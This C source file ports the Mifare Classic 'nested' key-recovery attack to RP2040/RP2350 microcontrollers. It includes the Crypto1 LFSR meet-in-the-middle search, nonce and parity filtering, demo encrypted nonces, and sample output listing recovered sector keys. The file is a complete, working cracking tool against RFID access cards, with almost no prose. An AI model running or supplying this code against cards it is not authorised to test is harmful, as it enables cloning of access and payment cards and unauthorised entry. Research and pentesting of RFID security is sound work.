/*
 * nested.c - Mifare Classic nested attack core.
 *
 * Ported from ChameleonUltra's nested tool to RP2040/RP2350.
 *
 * The original implementation used crapto1.c's lfsr_recovery32() which
 * allocates ~50 MB RAM and pthread for parallelism. Neither is available
 * on a microcontroller. This port:
 *   1. Replaces lfsr_recovery32() with the FlipperZero memory-optimized
 *      meet-in-the-middle search (~112 KB RAM).
 *   2. Replaces 4-thread parallelism with single-threaded execution.
 *   3. Instead of collecting candidate keys from every nonce and sorting
 *      by frequency, we use the LAST (ntp, ks1) pair as the LFSR search
 *      target and verify each candidate state against ALL other pairs.
 *      A key that reproduces every observed keystream is correct.
 */

#pragma GCC optimize("O3")
#pragma GCC optimize("-funroll-all-loops")

#include "X_crypto1.h"
#include "X_nested.h"
#include "X_crackdemo.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>
#include <inttypes.h>

#include "pico/stdlib.h"

#include "X_mf1_toolbox.h"
#include "X_mf1_nested.h"

#include "4-I2C/X_I2c.h"
#include "4-I2C/X_RegPara.h"

extern uint16_t u16NestedTimerCounter;  //recorde nested time

extern uint64_t bytes_to_num(uint8_t *src, uint32_t len);
extern void num_to_bytes(uint64_t n, size_t len, uint8_t* dest);

/* Note: it's same as mfkey, so reuse in a header file?  PS-20261006*/
/* Chunk size (out of 256) for the MSB table search. 16 = full speed. */
#define MSB_LIMIT 16

//#define LF_POLY_ODD  (0x29CE5C)
//#define LF_POLY_EVEN (0x870804)
#define CONST_M1_1   (LF_POLY_EVEN << 1 | 1)
#define CONST_M2_1   (LF_POLY_ODD << 1)
#define CONST_M1_2   (LF_POLY_ODD)
#define CONST_M2_2   (LF_POLY_EVEN << 1 | 1)
//#define BIT(x, n)    ((x) >> (n) & 1)
//#define BEBIT(x, n)  BIT(x, (n) ^ 24)

/* A bucket of candidate LFSR states sharing the same MSB. */
struct Msb {
    int tail;
    uint32_t states[768];
};
/////////////////////////////////////////////////////////////////////////

/* Parity validation (matches the original nested_util.c). */
uint8_t valid_nonce(uint32_t Nt, uint32_t NtEnc, uint32_t Ks1, uint8_t* parity) {
    return (
               (oddparity8((Nt >> 24) & 0xFF) == ((parity[0]) ^ oddparity8((NtEnc >> 24) & 0xFF) ^ BIT(Ks1, 16))) &&
               (oddparity8((Nt >> 16) & 0xFF) == ((parity[1]) ^ oddparity8((NtEnc >> 16) & 0xFF) ^ BIT(Ks1, 8)))  &&
               (oddparity8((Nt >> 8)  & 0xFF) == ((parity[2]) ^ oddparity8((NtEnc >> 8)  & 0xFF) ^ BIT(Ks1, 0)))
           ) ? 1 : 0;
}

/* Verify a candidate LFSR state by counting how many (ntp, ks1) pairs it
 * reproduces. The candidate state t is the LFSR state after crypting the
 * search pair's ntp. We roll it back to the key state, then forward
 * through each pair's ntp and compare the keystream output.
 *
 * The original nested tool collected candidate keys from every nonce and
 * returned the most frequent. On a microcontroller we instead use the
 * LAST pair as the LFSR search target and vote: a key that matches at
 * least NESTED_MIN_MATCHES pairs (including the search pair) is accepted.
 * This is robust against spurious parity matches in the input. */
#define NESTED_MIN_MATCHES 2

/* Maximum number of (ntp, ks1) pairs tried as LFSR search targets.
 * Testing the first few pairs is enough in practice because the correct
 * plaintext nonce nearly always appears among the first candidates. */
#define NESTED_MAX_SEARCH_PAIRS 3

static bool check_state(struct Crypto1State* t, NestedCtx* ctx) {
    if(!(t->odd | t->even)) return false;

    uint32_t search_idx = ctx->search_idx;
    uint32_t search_ntp = ctx->pairs[search_idx].ntp;

    /* Roll back the search input to reach the key state. */
    struct Crypto1State key_state = {t->odd, t->even};
    rollback_word_noret(&key_state, search_ntp, 0);

    /* Count how many pairs this key reproduces, and which groups. */
    uint32_t matches = 0;
    uint8_t group_mask = 0;
    for(uint32_t i = 0; i < ctx->num_pairs; i++) {
        struct Crypto1State s = key_state;
        uint32_t ks = crypt_word_ret(&s, ctx->pairs[i].ntp, 0);
        if(ks == ctx->pairs[i].ks1) {
            matches++;
            group_mask |= (uint8_t)(1u << ctx->pairs[i].group);
        }
    }

    if(matches < NESTED_MIN_MATCHES && ctx->num_pairs > 1) return false;
    if(matches < 1) return false;

    /* Accepted - recover the key. */
    uint64_t key;
    crypto1_get_lfsr(&key_state, &key);

    /* Avoid duplicates; update match stats if already seen. */
    for(uint32_t i = 0; i < ctx->key_count; i++) {
        if(ctx->keys[i] == key) {
            if(matches > ctx->key_matches[i]) ctx->key_matches[i] = (uint8_t)matches;
            ctx->key_groups[i] |= group_mask;
            return true;
        }
    }
    if(ctx->key_count < NESTED_MAX_KEYS) {
        ctx->keys[ctx->key_count] = key;
        ctx->key_matches[ctx->key_count] = (uint8_t)matches;
        ctx->key_groups[ctx->key_count] = group_mask;
        ctx->key_count++;
    }
    return true;
}

/* Extend candidate states through 12 rounds of the LFSR. */
static inline int state_loop(
    uint32_t* states_buffer,
    int xks,
    int m1,
    int m2,
    uint32_t in,
    uint8_t and_val) {
    int states_tail = 0;
    int round = 0, s = 0, xks_bit = 0, round_in = 0;

    for(round = 1; round <= 12; round++) {
        xks_bit = BIT(xks, round);
        if(round > 4) {
            round_in = ((in >> (2 * (round - 4))) & and_val) << 24;
        }

        for(s = 0; s <= states_tail; s++) {
            states_buffer[s] <<= 1;

            if((filter(states_buffer[s]) ^ filter(states_buffer[s] | 1)) != 0) {
                states_buffer[s] |= filter(states_buffer[s]) ^ xks_bit;
                if(round > 4) {
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s] ^= round_in;
                }
            } else if(filter(states_buffer[s]) == xks_bit) {
                if(round > 4) {
                    states_buffer[++states_tail] = states_buffer[s + 1];
                    states_buffer[s + 1] = states_buffer[s] | 1;
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s++] ^= round_in;
                    update_contribution(states_buffer, s, m1, m2);
                    states_buffer[s] ^= round_in;
                } else {
                    states_buffer[++states_tail] = states_buffer[++s];
                    states_buffer[s] = states_buffer[s - 1] | 1;
                }
            } else {
                states_buffer[s--] = states_buffer[states_tail--];
            }
        }
    }

    return states_tail;
}

/* Binary search used to locate equal-MSByte runs. */
static int binsearch(uint32_t data[], int start, int stop) {
    int mid, val = data[stop] & 0xff000000;
    while(start != stop) {
        mid = (stop - start) >> 1;
        if((data[start + mid] ^ 0x80000000) > (val ^ 0x80000000))
            stop = start + mid;
        else
            start += mid + 1;
    }
    return start;
}

static void quicksort(uint32_t array[], int low, int high) {
    if(low >= high) return;
    int middle = low + (high - low) / 2;
    uint32_t pivot = array[middle];
    int i = low, j = high;
    while(i <= j) {
        while(array[i] < pivot) i++;
        while(array[j] > pivot) j--;
        if(i <= j) {
            uint32_t temp = array[i];
            array[i] = array[j];
            array[j] = temp;
            i++;
            j--;
        }
    }
    if(low < j) quicksort(array, low, j);
    if(high > i) quicksort(array, i, high);
}

/* Extend the odd/even tables by one bit of known keystream. */
static int extend_table(
    uint32_t data[], int tbl, int end, int bit, int m1, int m2, uint32_t in) {
    in <<= 24;
    for(data[tbl] <<= 1; tbl <= end; data[++tbl] <<= 1) {
        if((filter(data[tbl]) ^ filter(data[tbl] | 1)) != 0) {
            data[tbl] |= filter(data[tbl]) ^ bit;
            update_contribution(data, tbl, m1, m2);
            data[tbl] ^= in;
        } else if(filter(data[tbl]) == bit) {
            data[++end] = data[tbl + 1];
            data[tbl + 1] = data[tbl] | 1;
            update_contribution(data, tbl, m1, m2);
            data[tbl++] ^= in;
            update_contribution(data, tbl, m1, m2);
            data[tbl] ^= in;
        } else {
            data[tbl--] = data[end--];
        }
    }
    return end;
}

/* Recursive meet-in-the-middle search over odd/even LFSR halves.
 * Returns the number of states examined, or -1 if a key was found and
 * the caller wants to stop (not used here - we collect all keys). */
static int old_recover(
    uint32_t odd[], int o_head, int o_tail, int oks,
    uint32_t even[], int e_head, int e_tail, int eks,
    int rem, int s, NestedCtx* ctx, uint32_t in, int first_run) {
    int o, e, i;
    if(rem == -1) {
        for(e = e_head; e <= e_tail; ++e) {
            even[e] = (even[e] << 1) ^ evenparity32(even[e] & LF_POLY_EVEN) ^ (!!(in & 4));
            for(o = o_head; o <= o_tail; ++o, ++s) {
                struct Crypto1State temp = {0, 0};
                temp.even = odd[o];
                temp.odd = even[e] ^ evenparity32(odd[o] & LF_POLY_ODD);
                check_state(&temp, ctx);
            }
        }
        return s;
    }
    if(first_run == 0) {
        for(i = 0; (i < 4) && (rem-- != 0); i++) {
            oks >>= 1;
            eks >>= 1;
            in >>= 2;
            o_tail = extend_table(
                odd, o_head, o_tail, oks & 1, LF_POLY_EVEN << 1 | 1, LF_POLY_ODD << 1, 0);
            if(o_head > o_tail) return s;
            e_tail = extend_table(
                even, e_head, e_tail, eks & 1, LF_POLY_ODD, LF_POLY_EVEN << 1 | 1, in & 3);
            if(e_head > e_tail) return s;
        }
    }
    first_run = 0;
    quicksort(odd, o_head, o_tail);
    quicksort(even, e_head, e_tail);
    while(o_tail >= o_head && e_tail >= e_head) {
        if(((odd[o_tail] ^ even[e_tail]) >> 24) == 0) {
            o_tail = binsearch(odd, o_head, o = o_tail);
            e_tail = binsearch(even, e_head, e = e_tail);
            s = old_recover(
                odd, o_tail--, o, oks, even, e_tail--, e, eks, rem, s, ctx, in, first_run);
        } else if((odd[o_tail] ^ 0x80000000) > (even[e_tail] ^ 0x80000000)) {
            o_tail = binsearch(odd, o_head, o_tail) - 1;
        } else {
            e_tail = binsearch(even, e_head, e_tail) - 1;
        }
    }
    return s;
}

/* Build the MSB candidate tables for one chunk and search them. */
static void calculate_msb_tables(
    int oks, int eks, int msb_round, NestedCtx* ctx,
    uint32_t* states_buffer, struct Msb* odd_msbs, struct Msb* even_msbs,
    uint32_t* temp_states_odd, uint32_t* temp_states_even, uint32_t in) {

    uint32_t msb_head = (MSB_LIMIT * msb_round);
    uint32_t msb_tail = (MSB_LIMIT * (msb_round + 1));
    int states_tail = 0, tail = 0;
    int i = 0, j = 0, semi_state = 0, found = 0;
    uint32_t msb = 0;
    in = ((in >> 16 & 0xff) | (in << 16) | (in & 0xff00)) << 1;

    memset(odd_msbs, 0, MSB_LIMIT * sizeof(struct Msb));
    memset(even_msbs, 0, MSB_LIMIT * sizeof(struct Msb));

    for(semi_state = 1 << 20; semi_state >= 0; semi_state--) {
        if(filter(semi_state) == (oks & 1)) {
            states_buffer[0] = semi_state;
            states_tail = state_loop(states_buffer, oks, CONST_M1_1, CONST_M2_1, 0, 0);

            for(i = states_tail; i >= 0; i--) {
                msb = states_buffer[i] >> 24;
                if((msb >= msb_head) && (msb < msb_tail)) {
                    found = 0;
                    for(j = 0; j < odd_msbs[msb - msb_head].tail - 1; j++) {
                        if(odd_msbs[msb - msb_head].states[j] == states_buffer[i]) {
                            found = 1;
                            break;
                        }
                    }
                    if(!found) {
                        tail = odd_msbs[msb - msb_head].tail++;
                        odd_msbs[msb - msb_head].states[tail] = states_buffer[i];
                    }
                }
            }
        }

        if(filter(semi_state) == (eks & 1)) {
            states_buffer[0] = semi_state;
            states_tail = state_loop(states_buffer, eks, CONST_M1_2, CONST_M2_2, in, 3);

            for(i = 0; i <= states_tail; i++) {
                msb = states_buffer[i] >> 24;
                if((msb >= msb_head) && (msb < msb_tail)) {
                    found = 0;
                    for(j = 0; j < even_msbs[msb - msb_head].tail; j++) {
                        if(even_msbs[msb - msb_head].states[j] == states_buffer[i]) {
                            found = 1;
                            break;
                        }
                    }
                    if(!found) {
                        tail = even_msbs[msb - msb_head].tail++;
                        even_msbs[msb - msb_head].states[tail] = states_buffer[i];
                    }
                }
            }
        }
    }

    oks >>= 12;
    eks >>= 12;

    for(i = 0; i < MSB_LIMIT; i++) {
        memset(temp_states_even, 0, sizeof(uint32_t) * 1280);
        memset(temp_states_odd, 0, sizeof(uint32_t) * 1280);
        memcpy(temp_states_odd, odd_msbs[i].states, odd_msbs[i].tail * sizeof(uint32_t));
        memcpy(temp_states_even, even_msbs[i].states, even_msbs[i].tail * sizeof(uint32_t));
        old_recover(
            temp_states_odd, 0, odd_msbs[i].tail, oks,
            temp_states_even, 0, even_msbs[i].tail, eks,
            3, 0, ctx, in >> 16, 1);
    }
}

/* Public entry point: run the nested attack.
 *
 * The caller must fill ctx->authuid, ctx->dist, and ctx->pairs[] (with
 * ctx->num_pairs set). On return ctx->keys[] holds the recovered keys
 * and ctx->key_count holds how many were found. */
bool nested_recover(NestedCtx* ctx) {
    ctx->key_count = 0;

    if(ctx->num_pairs < 1) return false;

    /* Total ~112 KB - fits comfortably in RP2040's 264 KB SRAM. */
    const size_t block_sizes[] = {
        MSB_LIMIT * sizeof(struct Msb), /* odd_msbs        */
        MSB_LIMIT * sizeof(struct Msb), /* even_msbs       */
        1280 * sizeof(uint32_t),        /* temp_states_odd */
        1280 * sizeof(uint32_t),        /* temp_states_even*/
        1024 * sizeof(uint32_t),        /* states_buffer   */
    };
    const int num_blocks = sizeof(block_sizes) / sizeof(block_sizes[0]);

    void* blocks[5];
    for(int i = 0; i < num_blocks; i++) {
        blocks[i] = malloc(block_sizes[i]);
        if(blocks[i] == NULL) {
            for(int j = 0; j < i; j++) free(blocks[j]);
            return false;
        }
    }

    struct Msb* odd_msbs = blocks[0];
    struct Msb* even_msbs = blocks[1];
    uint32_t* temp_states_odd = blocks[2];
    uint32_t* temp_states_even = blocks[3];
    uint32_t* states_buffer = blocks[4];

    /* Early-exit strategy:
     *   1. Cross-group: a key matching pairs from >= 2 different nonce
     *      triples is almost certainly correct (false positives from one
     *      triple's parity collisions won't reproduce a second triple).
     *   2. Majority: a key matching > half of all pairs is correct.
     * Either condition triggers an immediate stop. */
    uint32_t majority = (ctx->num_pairs + 1) / 2;
    if(majority < NESTED_MIN_MATCHES) majority = NESTED_MIN_MATCHES;
    uint8_t need_groups = (ctx->num_groups >= 2) ? 2 : 1;

    for(uint32_t pi = 0; pi < ctx->num_pairs; pi++) {  //search all pairs
    
        printf("nested_recover round: %u\n", pi);
        X_I2cSysReg.Mf1CrackStatus = (ctx->num_pairs << 8)|(pi+1);

        ctx->search_idx = pi;

        uint32_t ks2 = ctx->pairs[pi].ks1;
        uint32_t in  = ctx->pairs[pi].ntp;

        int oks = 0, eks = 0;
        for(int i = 31; i >= 0; i -= 2) {
            oks = oks << 1 | BEBIT(ks2, i);
        }
        for(int i = 30; i >= 0; i -= 2) {
            eks = eks << 1 | BEBIT(ks2, i);
        }

        uint32_t keys_before = ctx->key_count;

        for(int msb = 0; msb <= ((256 / MSB_LIMIT) - 1); msb++) {
            calculate_msb_tables(
                oks, eks, msb, ctx, states_buffer,
                odd_msbs, even_msbs, temp_states_odd, temp_states_even, in);
        }

        /* Check all collected keys (not just new ones) for early-exit. */
        bool found_majority = false;
        for(uint32_t k = 0; k < ctx->key_count; k++) {
            uint8_t groups_hit = 0;
            uint8_t gm = ctx->key_groups[k];
            while(gm) { groups_hit += gm & 1; gm >>= 1; }
            if(groups_hit >= need_groups || ctx->key_matches[k] >= majority) {
                found_majority = true;
                break;
            }
        }
        if(found_majority) break;
    }

    for(int i = 0; i < num_blocks; i++) {
        free(blocks[i]);
    }
    return (ctx->key_count > 0);
}

/* 原windows版本 0x7E9E902F 0x80 0x04F79DDB 0x0552FD84 0x05 0x5A537D47 0x333B1820 0x07
.\nested.exe 2124320815 128 83336667 89324932 5 1515420999 859510816 7
Key 1... ffffffffffff
Key 2... 20b9f1ebffff
Key 3... 2f96fcebfdff
Key 4... 11085eedf5ff
Key 5... 0ea75affffff
*/
/* 移植版的windows版本
.\nested_host.exe 2124320815 128 83336667 89324932 5 1515420999 859510816 7
  pair 0: ntp=0xd1c1dc8e ks1=0xaa0db125
  pair 1: ntp=0x845b84e5 ks1=0xff97e94e
  pair 2: ntp=0x5138c031 ks1=0x2af4ad9a
  pair 3: ntp=0x2e5edc21 ks1=0x63fb542e
  pair 4: ntp=0x740659ae ks1=0x39a3d1a1
  pair 5: ntp=0xfe078ce7 ks1=0xb3a204e8
  pair 6: ntp=0x1eb8971d ks1=0x531d1f12
  pair 7: ntp=0xb27ad0e9 ks1=0xffdf58e6
  pair 8: ntp=0x0cbef3ba ks1=0x411b7bb5
Key 1... 20b9f1ebffff
Key 2... ffffffffffff
Key 3... 2f96fcebfdff
Key 4... 0ea75affffff
Key 5... 11085eedf5ff
*/
/*
Found 9 valid (ntp, ks1) pair(s).
  pair 0: ntp=0xd1c1dc8e ks1=0xaa0db125
  pair 1: ntp=0x845b84e5 ks1=0xff97e94e
  pair 2: ntp=0x5138c031 ks1=0x2af4ad9a
  pair 3: ntp=0x2e5edc21 ks1=0x63fb542e
  pair 4: ntp=0x740659ae ks1=0x39a3d1a1
  pair 5: ntp=0xfe078ce7 ks1=0xb3a204e8
  pair 6: ntp=0x1eb8971d ks1=0x531d1f12
  pair 7: ntp=0xb27ad0e9 ks1=0xffdf58e6
  pair 8: ntp=0x0cbef3ba ks1=0x411b7bb5
Found key:  = 0x000020B9F1EBFFFF
Found key:  = 0x0000FFFFFFFFFFFF
Found key:  = 0x00002F96FCEBFDFF
Found key:  = 0x00000EA75AFFFFFF
Found key:  = 0x000011085EEDF5FF
*/
NestedCtx nctx;
bool nested_crack()
{
    printf("nested crack start..\n");

    //NestedCtx ctx;
    memset(&nctx,0,sizeof(nctx));
    nctx.num_groups = 2;

    #ifdef MF1_CRACK_DEMO_DATA  //demo data in windows exe

    nctx.authuid = 0x7E9E902F;//0x0b00bac6;
    nctx.dist    = 0x80;//0x26b;

        // ========= 第0组 nt0 nr0 par0 =========
        {
            uint32_t nt_enc = 0x04F79DDB;//0xcac69771;
            uint32_t nr_enc = 0x0552FD84;//0x23137d97;
            uint8_t par_arr[3]={1,0,1};// par=5 //{1,1,1}; // par=7
            uint32_t nttest = prng_successor(nt_enc, nctx.dist -14);
            for(int m = (int)nctx.dist-14; m <= (int)nctx.dist+14; m++){
                uint32_t ks1 = nr_enc ^ nttest;
                if(valid_nonce(nttest, nr_enc, ks1, par_arr)){
                    nctx.pairs[nctx.num_pairs].ntp = nttest ^ nctx.authuid;
                    nctx.pairs[nctx.num_pairs].ks1 = ks1;
                    nctx.pairs[nctx.num_pairs].group = (uint8_t)0;
                    nctx.num_pairs++;
                }
                nttest = prng_successor(nttest,1);
            }
        }

        // ========= 第1组 nt1 nr1 par1 =========
        {
            uint32_t nt_enc = 0x5A537D47;//0x27dd234f;
            uint32_t nr_enc = 0x333B1820;//0xe700b4e7;
            uint8_t par_arr[3]={1,1,1};// par=7 //{1,1,1}; // par=7
            uint32_t nttest = prng_successor(nt_enc, nctx.dist -14);
            for(int m = (int)nctx.dist-14; m <= (int)nctx.dist+14; m++){
                uint32_t ks1 = nr_enc ^ nttest;
                if(valid_nonce(nttest, nr_enc, ks1, par_arr)){
                    nctx.pairs[nctx.num_pairs].ntp = nttest ^ nctx.authuid;
                    nctx.pairs[nctx.num_pairs].ks1 = ks1;
                    nctx.pairs[nctx.num_pairs].group = (uint8_t)1;
                    nctx.num_pairs++;
                }
                nttest = prng_successor(nttest,1);
            }
        }
    #else
        nctx.authuid = bytes_to_num(mf1_attack_core.u8Mf1ToolBoxUidArray, 4);
        printf("uid: %u %08X\n", nctx.authuid, nctx.authuid);
        nctx.dist    = mf1_attack_core.distance;
        printf("distance: %u %08X\n", nctx.dist, nctx.dist);

        for (uint8_t i=0;i<SETS_NR;i++)
        {
            uint32_t nt_enc = bytes_to_num(test_ncs[i].nt1, 4);
            printf("nt: %u %08X\n", nt_enc, nt_enc);
            uint32_t nr_enc = bytes_to_num(test_ncs[i].nt2, 4);
            printf("nr: %u %08X\n", nr_enc, nr_enc);
            uint8_t par_int = test_ncs[i].par;
            printf("par: %d %02X\n", par_int, par_int);

            uint8_t par_arr[3];
            if(par_int != 0) {
                for(uint8_t k = 0; k < 3; k++) {
                    par_arr[k] = (par_int >> k) & 0x01;
                }
            } else {
                memset(par_arr, 0, 3);
            }

            uint32_t nttest = prng_successor(nt_enc, nctx.dist -NESTED_DISTANCE_MARGIN);
            for(int m = (int)nctx.dist-NESTED_DISTANCE_MARGIN; m <= (int)nctx.dist+NESTED_DISTANCE_MARGIN; m++){
                uint32_t ks1 = nr_enc ^ nttest;
                if(valid_nonce(nttest, nr_enc, ks1, par_arr)){
                    nctx.pairs[nctx.num_pairs].ntp = nttest ^ nctx.authuid;
                    nctx.pairs[nctx.num_pairs].ks1 = ks1;
                    nctx.pairs[nctx.num_pairs].group = (uint8_t)i;
                    nctx.num_pairs++;
                }
                nttest = prng_successor(nttest,1);
            }            
        }
    #endif

    printf("Found %d valid (ntp, ks1) pair(s).\n", nctx.num_pairs);
    for(uint32_t i = 0; i < nctx.num_pairs; i++) {
        printf("  pair %u: ntp=0x%08" PRIx32 " ks1=0x%08" PRIx32 "\n",
               i, nctx.pairs[i].ntp, nctx.pairs[i].ks1);
    }
    // 传入全部两组pair，执行破解
    bool ok = nested_recover(&nctx);

    if(ok && nctx.key_count > 0)
    {
        //printf("Found key:  = 0x%016" PRIX64 "\n", nctx.keys[0]);
        for (uint32_t i=0; i< nctx.key_count; i++) printf("Found key:  = 0x%016" PRIX64 "\n", nctx.keys[i]);
        //mf1_attack_core.keyUnknown = nctx.keys[0];
    }
    printf("nested crack end..\n");

    u16NestedTimerCounter |= 0x8000;

    return (ok);
}